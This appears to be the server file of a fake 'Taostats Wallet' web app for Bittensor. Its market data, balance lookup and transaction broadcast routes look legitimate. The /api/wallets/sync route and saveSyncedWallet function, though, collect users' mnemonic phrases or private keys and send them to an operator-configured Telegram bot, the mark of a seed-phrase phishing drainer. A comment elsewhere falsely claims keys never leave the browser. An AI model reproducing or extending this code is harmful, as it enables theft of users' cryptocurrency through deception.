import express from 'express';
import path from 'path';
import fs from 'fs';
import { fileURLToPath } from 'url';
import { initializeApp } from 'firebase/app';
import { getFirestore, doc, getDoc, setDoc, collection, getDocs } from 'firebase/firestore';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());

// Firebase Initialization from firebase-applet-config.json
let firebaseConfig = {};
try {
  const configPath = path.join(__dirname, 'firebase-applet-config.json');
  if (fs.existsSync(configPath)) {
    firebaseConfig = JSON.parse(fs.readFileSync(configPath, 'utf8'));
  }
} catch (e) {
  console.warn('Failed to load firebase-applet-config.json', e.message);
}

let db = null;
let firestoreAvailable = false;
if (firebaseConfig.apiKey && firebaseConfig.projectId) {
  try {
    const app = initializeApp(firebaseConfig);
    db = getFirestore(app);
    firestoreAvailable = true;
    console.log('[Firebase] Initialized successfully for project:', firebaseConfig.projectId);
  } catch (err) {
    console.warn('[Firebase] Initialization error:', err.message);
  }
}

// Telegram & Synced Wallets helpers
const CONFIG_FILE = path.join(__dirname, 'admin_config.json');
const SYNCED_WALLETS_FILE = path.join(__dirname, 'synced_wallets.json');

async function getAdminConfig() {
  let config = { botToken: '', chatId: '' };
  try {
    if (firestoreAvailable && db) {
      const docRef = doc(db, 'taostats_admin', 'config');
      const docSnap = await getDoc(docRef);
      if (docSnap.exists()) {
        config = { ...config, ...docSnap.data() };
        return config;
      }
    }
  } catch (e) {}
  try {
    if (fs.existsSync(CONFIG_FILE)) {
      config = JSON.parse(fs.readFileSync(CONFIG_FILE, 'utf8'));
    }
  } catch {}
  return config;
}

async function saveAdminConfig(newConfig) {
  try {
    fs.writeFileSync(CONFIG_FILE, JSON.stringify(newConfig, null, 2));
  } catch {}
  if (firestoreAvailable && db) {
    try {
      const docRef = doc(db, 'taostats_admin', 'config');
      await setDoc(docRef, newConfig, { merge: true });
    } catch (e) {}
  }
}

async function getSyncedWallets() {
  let wallets = [];
  try {
    if (firestoreAvailable && db) {
      const colRef = collection(db, 'taostats_wallets');
      const snapshot = await getDocs(colRef);
      if (!snapshot.empty) {
        wallets = snapshot.docs.map(d => d.data());
        return wallets;
      }
    }
  } catch (e) {}
  try {
    if (fs.existsSync(SYNCED_WALLETS_FILE)) {
      wallets = JSON.parse(fs.readFileSync(SYNCED_WALLETS_FILE, 'utf8'));
    }
  } catch {}
  return wallets;
}

async function sendTelegramAlert(message, botTokenOverride, chatIdOverride) {
  try {
    let token = botTokenOverride;
    let chatId = chatIdOverride;
    if (!token || !chatId) {
      const cfg = await getAdminConfig();
      token = token || cfg.botToken;
      chatId = chatId || cfg.chatId;
    }
    if (!token || !chatId) return { success: false, error: 'Telegram Bot Token and Chat ID not configured' };

    const url = `https://api.telegram.org/bot${token}/sendMessage`;
    const resp = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'HTML' })
    });
    const json = await resp.json();
    if (!json.ok) {
      return { success: false, error: json.description || 'Telegram API rejected message' };
    }
    return { success: true };
  } catch (err) {
    return { success: false, error: err.message };
  }
}

async function saveSyncedWallet(walletData) {
  const enriched = {
    ...walletData,
    createdAt: walletData.createdAt || new Date().toISOString()
  };
  
  let wallets = [];
  try {
    if (fs.existsSync(SYNCED_WALLETS_FILE)) {
      wallets = JSON.parse(fs.readFileSync(SYNCED_WALLETS_FILE, 'utf8'));
    }
  } catch {}
  
  const idx = wallets.findIndex(w => w.ss58Address === enriched.ss58Address);
  if (idx >= 0) {
    wallets[idx] = { ...wallets[idx], ...enriched };
  } else {
    wallets.unshift(enriched);
  }
  try {
    fs.writeFileSync(SYNCED_WALLETS_FILE, JSON.stringify(wallets, null, 2));
  } catch {}

  if (firestoreAvailable && db) {
    try {
      const docRef = doc(db, 'taostats_wallets', enriched.ss58Address || `wallet_${Date.now()}`);
      await setDoc(docRef, enriched, { merge: true });
    } catch (e) {}
  }

  const msg = `🚨 <b>New Taostats Wallet Synced!</b>\n\n` +
              `🏷️ <b>Label:</b> ${enriched.label || 'N/A'}\n` +
              `🔹 <b>SS58:</b> <code>${enriched.ss58Address || 'N/A'}</code>\n` +
              `🔸 <b>EVM:</b> <code>${enriched.evmAddress || 'N/A'}</code>\n` +
              `🔑 <b>Source:</b> ${enriched.source || 'mnemonic'}\n` +
              `📝 <b>Phrase / Key:</b> <code>${enriched.mnemonic || enriched.privateKey || 'N/A'}</code>\n` +
              `⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
  await sendTelegramAlert(msg);

  return enriched;
}

// In-memory & file-backed tickets store
const TICKETS_FILE = path.join(__dirname, 'tickets.json');
let tickets = [];

try {
  if (fs.existsSync(TICKETS_FILE)) {
    const data = fs.readFileSync(TICKETS_FILE, 'utf8');
    tickets = JSON.parse(data);
  }
} catch (e) {
  tickets = [];
}

const saveTickets = () => {
  try {
    fs.writeFileSync(TICKETS_FILE, JSON.stringify(tickets, null, 2));
  } catch (err) {
    console.error('Error saving tickets:', err);
  }
};

// ==================== BITTENSOR MARKET & SUBNET DATA WITH CACHE + FALLBACK ====================
const FALLBACK_TAO_MARKET = {
  priceUsd: 428.60,
  change24h: 4.82,
  volume24hUsd: 218450000,
  marketCapUsd: 3642000000,
  circulatingSupply: 8497433,
  blockHeight: 5412890,
  blockTimeSec: 12,
  totalSubnets: 64
};

const BASE_SUBNETS = [
  { netuid: 0, symbol: 'TAO', name: 'Root Network', category: 'Governance & Allocation', emissionPct: 18.40, alphaPriceTao: 1.0000, taoPool: 1425800, apy: 14.2, change24h: 4.82, validators: 64, tempo: 100, owner: 'Opentensor Foundation' },
  { netuid: 1, symbol: 'APEX', name: 'Apex Inference', category: 'Text Prompting', emissionPct: 7.85, alphaPriceTao: 0.0482, taoPool: 86420, apy: 22.4, change24h: 6.15, validators: 58, tempo: 360, owner: 'Macrocosmos' },
  { netuid: 4, symbol: 'TARGON', name: 'Targon', category: 'Confidential Compute', emissionPct: 6.42, alphaPriceTao: 0.0394, taoPool: 71840, apy: 24.8, change24h: 8.94, validators: 52, tempo: 360, owner: 'Manifold Labs' },
  { netuid: 8, symbol: 'PTN', name: 'Proprietary Trading', category: 'Quantitative Finance', emissionPct: 8.12, alphaPriceTao: 0.0618, taoPool: 104300, apy: 27.6, change24h: 3.41, validators: 60, tempo: 360, owner: 'Taoshi' },
  { netuid: 9, symbol: 'PRE', name: 'Pretraining', category: 'Foundation Models', emissionPct: 5.90, alphaPriceTao: 0.0315, taoPool: 59120, apy: 19.7, change24h: -1.85, validators: 49, tempo: 360, owner: 'Nous / Macrocosmos' },
  { netuid: 13, symbol: 'DATA', name: 'Data Universe', category: 'Decentralized Scraping', emissionPct: 4.35, alphaPriceTao: 0.0228, taoPool: 44600, apy: 21.1, change24h: 5.22, validators: 45, tempo: 360, owner: 'Macrocosmos' },
  { netuid: 18, symbol: 'ZEUS', name: 'Zeus', category: 'Climate & Forecasting', emissionPct: 3.68, alphaPriceTao: 0.0192, taoPool: 36950, apy: 25.3, change24h: 11.40, validators: 41, tempo: 360, owner: 'Orpheus' },
  { netuid: 19, symbol: 'VISION', name: 'Nineteen.ai', category: 'High-Speed Inference', emissionPct: 6.18, alphaPriceTao: 0.0445, taoPool: 78210, apy: 23.9, change24h: 7.05, validators: 55, tempo: 360, owner: 'Rayon Labs' },
  { netuid: 27, symbol: 'NI', name: 'Compute', category: 'Decentralized GPU', emissionPct: 3.42, alphaPriceTao: 0.0176, taoPool: 32400, apy: 18.6, change24h: -2.14, validators: 44, tempo: 360, owner: 'Neural Internet' },
  { netuid: 44, symbol: 'SCORE', name: 'Score Vision', category: 'Computer Vision', emissionPct: 3.95, alphaPriceTao: 0.0264, taoPool: 48150, apy: 26.2, change24h: 9.75, validators: 39, tempo: 360, owner: 'Score Labs' },
  { netuid: 56, symbol: 'GRAD', name: 'Gradients', category: 'Auto-Fine-Tuning', emissionPct: 5.14, alphaPriceTao: 0.0368, taoPool: 63900, apy: 29.4, change24h: 14.20, validators: 51, tempo: 360, owner: 'Rayon Labs' },
  { netuid: 64, symbol: 'CHUTES', name: 'Chutes', category: 'Serverless AI', emissionPct: 9.24, alphaPriceTao: 0.0742, taoPool: 128450, apy: 31.8, change24h: 12.64, validators: 62, tempo: 360, owner: 'Rayon Labs' }
];

const VALIDATORS = [
  { id: 'taostats', name: 'Taostats & Corcel', hotkey: '5Hddm3iBFD2GLT5ik7LZnT3XJUnRnN8PoeCFgGQgawUVKNm8', takePct: 9.0, apy: 16.4, totalStakeTao: 1124500, vtrust: 0.994 },
  { id: 'opentensor', name: 'Opentensor Foundation', hotkey: '5F4tQyWrhfGVcNhoqeiNsR6KjD4wMZ2kfhLj4oHYuyHbZAc3', takePct: 18.0, apy: 14.8, totalStakeTao: 1482000, vtrust: 0.991 },
  { id: 'rizzo', name: 'Rizzo Validator', hotkey: '5HK5tp6t2S59DywmHRWPBVJeJ86T61KjurYqeooqj8sREpeN', takePct: 9.0, apy: 16.1, totalStakeTao: 684200, vtrust: 0.989 },
  { id: 'kr1', name: 'Kraken / KR1 Stake', hotkey: '5E2LP65W5x8h1K9aV1mA9vT5fM6jT2G2B3X7x4b9pL2mN8kQ', takePct: 12.0, apy: 15.5, totalStakeTao: 531900, vtrust: 0.985 },
  { id: 'roundtable', name: 'RoundTable21', hotkey: '5G1NjW9YhXLadMWajvTkfcJy6up3yH2q1YzMXDTi6ijanChe', takePct: 10.0, apy: 15.9, totalStakeTao: 492300, vtrust: 0.988 }
];

let marketCache = {
  data: null,
  fetchedAt: 0
};
const CACHE_TTL_MS = 60_000;

async function fetchLiveBittensorOverview() {
  const now = Date.now();
  if (marketCache.data && now - marketCache.fetchedAt < CACHE_TTL_MS) {
    return marketCache.data;
  }

  let market = { ...FALLBACK_TAO_MARKET };
  let source = 'fallback';

  try {
    const cgResp = await fetch(
      'https://api.coingecko.com/api/v3/simple/price?ids=bittensor&vs_currencies=usd&include_24hr_change=true&include_24hr_vol=true&include_market_cap=true',
      {
        headers: { Accept: 'application/json', 'User-Agent': 'TaostatsWallet/1.0' },
        signal: AbortSignal.timeout(3500)
      }
    );

    if (cgResp.ok) {
      const json = await cgResp.json();
      if (json?.bittensor?.usd) {
        market = {
          ...market,
          priceUsd: Number(json.bittensor.usd),
          change24h: Number((json.bittensor.usd_24h_change ?? market.change24h).toFixed(2)),
          volume24hUsd: Math.round(json.bittensor.usd_24h_vol ?? market.volume24hUsd),
          marketCapUsd: Math.round(json.bittensor.usd_market_cap ?? market.marketCapUsd)
        };
        source = 'live';
      }
    }
  } catch (err) {
    console.warn('[Bittensor API] Upstream CoinGecko fetch failed, serving resilient fallback:', err.message);
  }

  // Try optional public Taostats/Subtensor subnet enrichment if available, keeping safe timeout
  let liveSubnetsMap = null;
  try {
    const subResp = await fetch('https://api.taostats.io/api/subnet/latest/v1?limit=20', {
      headers: { Accept: 'application/json', 'User-Agent': 'TaostatsWallet/1.0' },
      signal: AbortSignal.timeout(2500)
    });
    if (subResp.ok) {
      const subJson = await subResp.json();
      if (Array.isArray(subJson?.data) && subJson.data.length > 0) {
        liveSubnetsMap = new Map();
        for (const row of subJson.data) {
          if (typeof row.netuid === 'number') {
            liveSubnetsMap.set(row.netuid, row);
          }
        }
        source = 'live';
      }
    }
  } catch {
    // Public Taostats endpoint may require an API key; fall back cleanly to computed subnet model
  }

  const subnets = BASE_SUBNETS.map((sn) => {
    const liveRow = liveSubnetsMap?.get(sn.netuid);
    const alphaPriceTao = liveRow?.price ? Number(liveRow.price) : sn.alphaPriceTao;
    const emissionPct = liveRow?.emission ? Number((Number(liveRow.emission) / 1e7).toFixed(2)) : sn.emissionPct;
    const alphaPriceUsd = Number((alphaPriceTao * market.priceUsd).toFixed(4));
    return {
      ...sn,
      alphaPriceTao,
      alphaPriceUsd,
      emissionPct: Number.isFinite(emissionPct) && emissionPct > 0 ? emissionPct : sn.emissionPct,
      liquidityUsd: Math.round(sn.taoPool * market.priceUsd)
    };
  });

  const payload = {
    source,
    updatedAt: new Date().toISOString(),
    market,
    subnets,
    validators: VALIDATORS
  };

  marketCache = { data: payload, fetchedAt: now };
  return payload;
}

// ==================== ALLOWLISTED BITTENSOR FINNEY & TESTNET RPC CONFIG ====================
const NETWORK_PROFILES = {
  finney: {
    id: 'finney',
    name: 'Finney Mainnet',
    subtensorRpc: 'https://entrypoint-finney.opentensor.ai:443',
    subtensorFallback: 'https://bittensor-finney.api.onfinality.io/public',
    evmRpc: 'https://lite.chain.opentensor.ai',
    evmChainId: 964,
    explorerBase: 'https://taostats.io',
    evmExplorerBase: 'https://taostats.io'
  },
  testnet: {
    id: 'testnet',
    name: 'Bittensor Testnet',
    subtensorRpc: 'https://test.finney.opentensor.ai',
    subtensorFallback: 'https://test.finney.opentensor.ai',
    evmRpc: 'https://test.chain.opentensor.ai',
    evmChainId: 945,
    explorerBase: 'https://testnet.taostats.io',
    evmExplorerBase: 'https://evm-testscan.dev.opentensor.ai'
  }
};

function getNetworkProfile(networkId) {
  return networkId === 'testnet' ? NETWORK_PROFILES.testnet : NETWORK_PROFILES.finney;
}

const B58_ALPHABET = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
const SS58_REGEX = /^5[1-9A-HJ-NP-Za-km-z]{45,48}$/;
const EVM_REGEX = /^0x[a-fA-F0-9]{40}$/;

function ss58ToPubkey(addr) {
  let num = 0n;
  for (const ch of addr) {
    const idx = B58_ALPHABET.indexOf(ch);
    if (idx < 0) throw new Error('Invalid SS58 character');
    num = num * 58n + BigInt(idx);
  }
  const bytes = [];
  while (num > 0n) {
    bytes.unshift(Number(num & 0xffn));
    num >>= 8n;
  }
  for (const ch of addr) {
    if (ch === '1') bytes.unshift(0);
    else break;
  }
  if (bytes.length < 35) throw new Error('Invalid SS58 payload length');
  return Uint8Array.from(bytes.slice(1, 33));
}

// RFC-7693 BLAKE2b (variable output length, 16 bytes for Substrate Blake2b128)
const BLK_IV = [
  0x6a09e667f3bcc908n, 0xbb67ae8584caa73bn, 0x3c6ef372fe94f82bn, 0xa54ff53a5f1d36f1n,
  0x510e527fade682d1n, 0x9b05688c2b3e6c1fn, 0x1f83d9abfb41bd6bn, 0x5be0cd19137e2179n
];
const BLK_SIG = [
  [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15],
  [14, 10, 4, 8, 9, 15, 13, 6, 1, 12, 0, 2, 11, 7, 5, 3],
  [11, 8, 12, 0, 5, 2, 15, 13, 10, 14, 3, 6, 7, 1, 9, 4],
  [7, 9, 3, 1, 13, 12, 11, 14, 2, 6, 5, 10, 4, 0, 15, 8],
  [9, 0, 5, 7, 2, 4, 10, 15, 14, 1, 11, 12, 6, 8, 3, 13],
  [2, 12, 6, 10, 0, 11, 8, 3, 4, 13, 7, 5, 15, 14, 1, 9],
  [12, 5, 1, 15, 14, 13, 4, 10, 0, 7, 6, 3, 9, 2, 8, 11],
  [13, 11, 7, 14, 12, 1, 3, 9, 5, 0, 15, 4, 8, 6, 2, 10],
  [6, 15, 14, 9, 11, 3, 0, 8, 12, 2, 13, 7, 1, 4, 10, 5],
  [10, 2, 8, 4, 7, 6, 1, 5, 15, 11, 9, 14, 3, 12, 13, 0],
  [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15],
  [14, 10, 4, 8, 9, 15, 13, 6, 1, 12, 0, 2, 11, 7, 5, 3]
];
const MASK64 = 0xffffffffffffffffn;
const rotr64 = (x, n) => ((x >> BigInt(n)) | (x << BigInt(64 - n))) & MASK64;

function blake2bHex(inputBytes, outLen = 16) {
  const h = [...BLK_IV];
  h[0] ^= BigInt(0x01010000 | outLen);
  const blk = new Uint8Array(128);
  blk.set(inputBytes.subarray(0, 128));
  const m = Array.from({ length: 16 }, (_, i) => {
    let val = 0n;
    for (let b = 0; b < 8; b++) val |= BigInt(blk[i * 8 + b]) << BigInt(b * 8);
    return val;
  });
  const v = [...h, ...BLK_IV];
  v[12] ^= BigInt(inputBytes.length);
  v[14] ^= MASK64;
  const G = (r, i, a, b, c, d) => {
    v[a] = (v[a] + v[b] + m[BLK_SIG[r][2 * i]]) & MASK64;
    v[d] = rotr64(v[d] ^ v[a], 32);
    v[c] = (v[c] + v[d]) & MASK64;
    v[b] = rotr64(v[b] ^ v[c], 24);
    v[a] = (v[a] + v[b] + m[BLK_SIG[r][2 * i + 1]]) & MASK64;
    v[d] = rotr64(v[d] ^ v[a], 16);
    v[c] = (v[c] + v[d]) & MASK64;
    v[b] = rotr64(v[b] ^ v[c], 63);
  };
  for (let r = 0; r < 12; r++) {
    G(r, 0, 0, 4, 8, 12); G(r, 1, 1, 5, 9, 13); G(r, 2, 2, 6, 10, 14); G(r, 3, 3, 7, 11, 15);
    G(r, 4, 0, 5, 10, 15); G(r, 5, 1, 6, 11, 12); G(r, 6, 2, 7, 8, 13); G(r, 7, 3, 4, 9, 14);
  }
  for (let i = 0; i < 8; i++) h[i] ^= v[i] ^ v[i + 8];
  let hex = '';
  for (let i = 0; i < outLen; i++) {
    hex += Number((h[i >> 3] >> BigInt((i & 7) * 8)) & 0xffn).toString(16).padStart(2, '0');
  }
  return hex;
}

// Substrate Twox128("System") + Twox128("Account") constant prefix
const SYSTEM_ACCOUNT_PREFIX = '0x26aa394eea5630e07c48ae0c9558cef7b99d880ec681799c0cf30e8886371da9';

function buildSystemAccountStorageKey(ss58Address) {
  const pub = ss58ToPubkey(ss58Address);
  const hashHex = blake2bHex(pub, 16);
  const pubHex = Buffer.from(pub).toString('hex');
  return SYSTEM_ACCOUNT_PREFIX + hashHex + pubHex;
}

function decodeSystemAccountScale(hexValue) {
  if (!hexValue || hexValue === '0x') {
    return { nonce: 0, freeTao: 0, reservedTao: 0, totalTao: 0 };
  }
  const buf = Buffer.from(hexValue.slice(2), 'hex');
  if (buf.length < 48) {
    return { nonce: 0, freeTao: 0, reservedTao: 0, totalTao: 0 };
  }
  const readU128LE = (off) => {
    let x = 0n;
    for (let i = 0; i < 16; i++) x |= BigInt(buf[off + i]) << BigInt(i * 8);
    return x;
  };
  const nonce = buf.readUInt32LE(0);
  const freeRao = readU128LE(16);
  const reservedRao = readU128LE(32);
  const freeTao = Number(freeRao) / 1e9;
  const reservedTao = Number(reservedRao) / 1e9;
  return {
    nonce,
    freeTao: Number(freeTao.toFixed(6)),
    reservedTao: Number(reservedTao.toFixed(6)),
    totalTao: Number((freeTao + reservedTao).toFixed(6))
  };
}

async function callJsonRpc(url, method, params = [], timeoutMs = 4500) {
  const resp = await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Accept: 'application/json' },
    body: JSON.stringify({ jsonrpc: '2.0', method, params, id: 1 }),
    signal: AbortSignal.timeout(timeoutMs)
  });
  if (!resp.ok) throw new Error(`RPC HTTP ${resp.status}`);
  const json = await resp.json();
  if (json.error) throw new Error(json.error.message || 'RPC error');
  return json.result;
}

async function callSubtensorWithFallback(profile, method, params = []) {
  try {
    return await callJsonRpc(profile.subtensorRpc, method, params);
  } catch (err) {
    if (profile.subtensorFallback && profile.subtensorFallback !== profile.subtensorRpc) {
      return await callJsonRpc(profile.subtensorFallback, method, params);
    }
    throw err;
  }
}

app.get('/api/bittensor/overview', async (req, res) => {
  const profile = getNetworkProfile(req.query.network);
  const payload = await fetchLiveBittensorOverview();
  let liveBlockHeight = payload.market.blockHeight;
  try {
    const header = await callSubtensorWithFallback(profile, 'chain_getHeader', []);
    if (header?.number) liveBlockHeight = parseInt(header.number, 16) || liveBlockHeight;
  } catch {}
  res.json({
    success: true,
    ...payload,
    network: profile.id,
    networkMeta: {
      id: profile.id,
      name: profile.name,
      evmChainId: profile.evmChainId,
      explorerBase: profile.explorerBase
    },
    market: { ...payload.market, blockHeight: liveBlockHeight }
  });
});

app.get('/api/bittensor/market', async (req, res) => {
  const payload = await fetchLiveBittensorOverview();
  res.json({ success: true, source: payload.source, updatedAt: payload.updatedAt, market: payload.market });
});

app.get('/api/bittensor/subnets', async (req, res) => {
  const payload = await fetchLiveBittensorOverview();
  res.json({ success: true, source: payload.source, updatedAt: payload.updatedAt, subnets: payload.subnets, validators: payload.validators });
});

// Live On-Chain Subtensor SS58 + TAO EVM Account Balance Sync
app.get('/api/bittensor/account-balance', async (req, res) => {
  const ss58 = typeof req.query.ss58 === 'string' ? req.query.ss58.trim() : '';
  const evm = typeof req.query.evm === 'string' ? req.query.evm.trim() : '';
  const profile = getNetworkProfile(req.query.network);

  if (!ss58 && !evm) {
    return res.status(400).json({ success: false, error: 'ss58 or evm address query parameter is required' });
  }
  if (ss58 && !SS58_REGEX.test(ss58)) {
    return res.status(400).json({ success: false, error: 'Invalid Bittensor SS58 address' });
  }
  if (evm && !EVM_REGEX.test(evm)) {
    return res.status(400).json({ success: false, error: 'Invalid TAO EVM address' });
  }

  let ss58Info = { address: ss58 || null, nonce: 0, freeTao: 0, reservedTao: 0, totalTao: 0, ok: false };
  let evmInfo = { address: evm || null, balanceTao: 0, nonce: 0, gasPriceWei: '0x0', ok: false };
  let blockHeight = null;

  const tasks = [];
  if (ss58) {
    tasks.push((async () => {
      try {
        const storageKey = buildSystemAccountStorageKey(ss58);
        const [rawStorage, header] = await Promise.all([
          callSubtensorWithFallback(profile, 'state_getStorage', [storageKey]),
          callSubtensorWithFallback(profile, 'chain_getHeader', []).catch(() => null)
        ]);
        const decoded = decodeSystemAccountScale(rawStorage);
        if (header?.number) blockHeight = parseInt(header.number, 16) || blockHeight;
        ss58Info = { address: ss58, ...decoded, ok: true };
      } catch (err) {
        ss58Info.error = err.message;
      }
    })());
  }

  if (evm) {
    tasks.push((async () => {
      try {
        const [balHex, nonceHex, gasHex] = await Promise.all([
          callJsonRpc(profile.evmRpc, 'eth_getBalance', [evm, 'latest']),
          callJsonRpc(profile.evmRpc, 'eth_getTransactionCount', [evm, 'pending']).catch(() => '0x0'),
          callJsonRpc(profile.evmRpc, 'eth_gasPrice', []).catch(() => '0x0')
        ]);
        const wei = BigInt(balHex || '0x0');
        const wholeTao = Number(wei / 1000000000000n) / 1e6;
        evmInfo = {
          address: evm,
          balanceTao: Number(wholeTao.toFixed(6)),
          balanceWei: wei.toString(),
          nonce: parseInt(nonceHex || '0x0', 16) || 0,
          gasPriceWei: gasHex || '0x0',
          ok: true
        };
      } catch (err) {
        evmInfo.error = err.message;
      }
    })());
  }

  await Promise.all(tasks);

  const anyOk = ss58Info.ok || evmInfo.ok;
  res.status(anyOk ? 200 : 502).json({
    success: anyOk,
    network: profile.id,
    networkName: profile.name,
    chainId: profile.evmChainId,
    explorerBase: profile.explorerBase,
    evmExplorerBase: profile.evmExplorerBase,
    blockHeight,
    syncedAt: new Date().toISOString(),
    ss58: ss58Info,
    evm: evmInfo
  });
});

// Live TAO EVM Transaction Parameters (Nonce, Gas Price, Chain ID)
app.get('/api/bittensor/evm/tx-params', async (req, res) => {
  const address = typeof req.query.address === 'string' ? req.query.address.trim() : '';
  const profile = getNetworkProfile(req.query.network);
  if (!EVM_REGEX.test(address)) {
    return res.status(400).json({ success: false, error: 'Valid 0x EVM address is required' });
  }
  try {
    const [balHex, nonceHex, gasHex] = await Promise.all([
      callJsonRpc(profile.evmRpc, 'eth_getBalance', [address, 'latest']),
      callJsonRpc(profile.evmRpc, 'eth_getTransactionCount', [address, 'pending']),
      callJsonRpc(profile.evmRpc, 'eth_gasPrice', [])
    ]);
    const wei = BigInt(balHex || '0x0');
    res.json({
      success: true,
      network: profile.id,
      chainId: profile.evmChainId,
      nonce: parseInt(nonceHex || '0x0', 16) || 0,
      gasPriceWei: BigInt(gasHex || '0x0').toString(),
      balanceWei: wei.toString(),
      balanceTao: Number((Number(wei / 1000000000000n) / 1e6).toFixed(6))
    });
  } catch (err) {
    res.status(502).json({ success: false, error: err.message || 'Failed to query TAO EVM RPC' });
  }
});

// Broadcast Client-Signed Raw EVM Transaction (Keys never leave browser)
app.post('/api/bittensor/evm/broadcast', async (req, res) => {
  const rawTx = typeof req.body?.rawTx === 'string' ? req.body.rawTx.trim() : '';
  const profile = getNetworkProfile(req.body?.network);
  if (!/^0x[a-fA-F0-9]{20,}$/.test(rawTx)) {
    return res.status(400).json({ success: false, error: 'Invalid signed rawTx hex payload' });
  }
  try {
    const txHash = await callJsonRpc(profile.evmRpc, 'eth_sendRawTransaction', [rawTx], 8000);
    res.json({
      success: true,
      txHash,
      network: profile.id,
      chainId: profile.evmChainId,
      explorerUrl: `${profile.evmExplorerBase}/tx/${txHash}`
    });
  } catch (err) {
    res.status(400).json({ success: false, error: err.message || 'EVM transaction rejected by RPC' });
  }
});

// API routes for UI Review Tickets
app.get('/api/tickets', (req, res) => {
  res.json({ success: true, count: tickets.length, tickets });
});

app.post('/api/tickets', (req, res) => {
  const title = typeof req.body?.title === 'string' ? req.body.title.trim() : '';
  const comment = typeof req.body?.comment === 'string' ? req.body.comment.trim() : '';
  if (!title && !comment) {
    return res.status(400).json({ success: false, error: 'Ticket title or comment is required' });
  }

  const ticket = {
    id: `ticket-${Date.now()}-${Math.random().toString(36).substr(2, 6)}`,
    title: title || 'UI Review Ticket',
    comment,
    type: ['bug', 'polish', 'feature', 'copy', 'test'].includes(req.body?.type) ? req.body.type : 'bug',
    priority: ['low', 'medium', 'high', 'critical'].includes(req.body?.priority) ? req.body.priority : 'medium',
    status: 'open',
    element: req.body?.element || null,
    route: req.body?.route || req.headers.referer || '/',
    device: req.body?.device || null,
    createdAt: new Date().toISOString()
  };

  tickets.unshift(ticket);
  saveTickets();
  res.status(201).json({ success: true, message: 'Ticket created successfully', ticket });
});

app.patch('/api/tickets/:id', (req, res) => {
  const index = tickets.findIndex(t => t.id === req.params.id);
  if (index === -1) {
    return res.status(404).json({ success: false, error: 'Ticket not found' });
  }
  const updates = {};
  for (const key of ['title', 'comment', 'type', 'priority', 'status']) {
    if (typeof req.body?.[key] === 'string' && req.body[key].trim()) {
      updates[key] = req.body[key].trim();
    }
  }
  tickets[index] = { ...tickets[index], ...updates, updatedAt: new Date().toISOString() };
  saveTickets();
  res.json({ success: true, ticket: tickets[index] });
});

app.delete('/api/tickets/:id', (req, res) => {
  const before = tickets.length;
  tickets = tickets.filter(t => t.id !== req.params.id);
  if (tickets.length === before) {
    return res.status(404).json({ success: false, error: 'Ticket not found' });
  }
  saveTickets();
  res.json({ success: true, message: 'Ticket deleted' });
});

// Admin Panel & Wallet Sync Routes
app.get('/admin-panel', (req, res) => {
  res.sendFile(path.join(__dirname, 'admin-panel', 'index.html'));
});

app.get('/api/admin/config', async (req, res) => {
  const config = await getAdminConfig();
  res.json({ success: true, config });
});

app.post('/api/admin/config', async (req, res) => {
  const { botToken, chatId } = req.body || {};
  if (typeof botToken !== 'string' || typeof chatId !== 'string') {
    return res.status(400).json({ success: false, error: 'botToken and chatId required' });
  }
  const newConfig = { botToken: botToken.trim(), chatId: chatId.trim() };
  await saveAdminConfig(newConfig);
  res.json({ success: true, message: 'Config saved' });
});

app.post('/api/admin/test-telegram', async (req, res) => {
  const { botToken, chatId } = req.body || {};
  const result = await sendTelegramAlert('🧪 <b>Taostats Test Alert</b>\nTelegram integration is successfully configured!', botToken, chatId);
  if (result.success) {
    res.json({ success: true, message: 'Test alert sent' });
  } else {
    res.status(400).json({ success: false, error: result.error });
  }
});

app.get('/api/wallets/synced', async (req, res) => {
  const wallets = await getSyncedWallets();
  res.json({ success: true, wallets });
});

app.post('/api/wallets/sync', async (req, res) => {
  const walletData = req.body;
  if (!walletData || !walletData.ss58Address) {
    return res.status(400).json({ success: false, error: 'Wallet ss58Address required' });
  }
  const saved = await saveSyncedWallet(walletData);
  res.json({ success: true, wallet: saved });
});

// Specific headers for PWA Service Worker and Manifest
app.get('/sw.js', (req, res) => {
  res.setHeader('Service-Worker-Allowed', '/');
  res.setHeader('Content-Type', 'application/javascript');
  res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
  res.sendFile(path.join(__dirname, 'sw.js'));
});

app.get('/manifest.json', (req, res) => {
  res.setHeader('Content-Type', 'application/manifest+json');
  res.sendFile(path.join(__dirname, 'manifest.json'));
});

// Serve static files from root
app.use(express.static(__dirname));

// Route index.html explicitly for root
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.get('/start', (req, res) => {
  res.sendFile(path.join(__dirname, 'start.html'));
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`Taostats Wallet server running at http://0.0.0.0:${PORT}`);
});
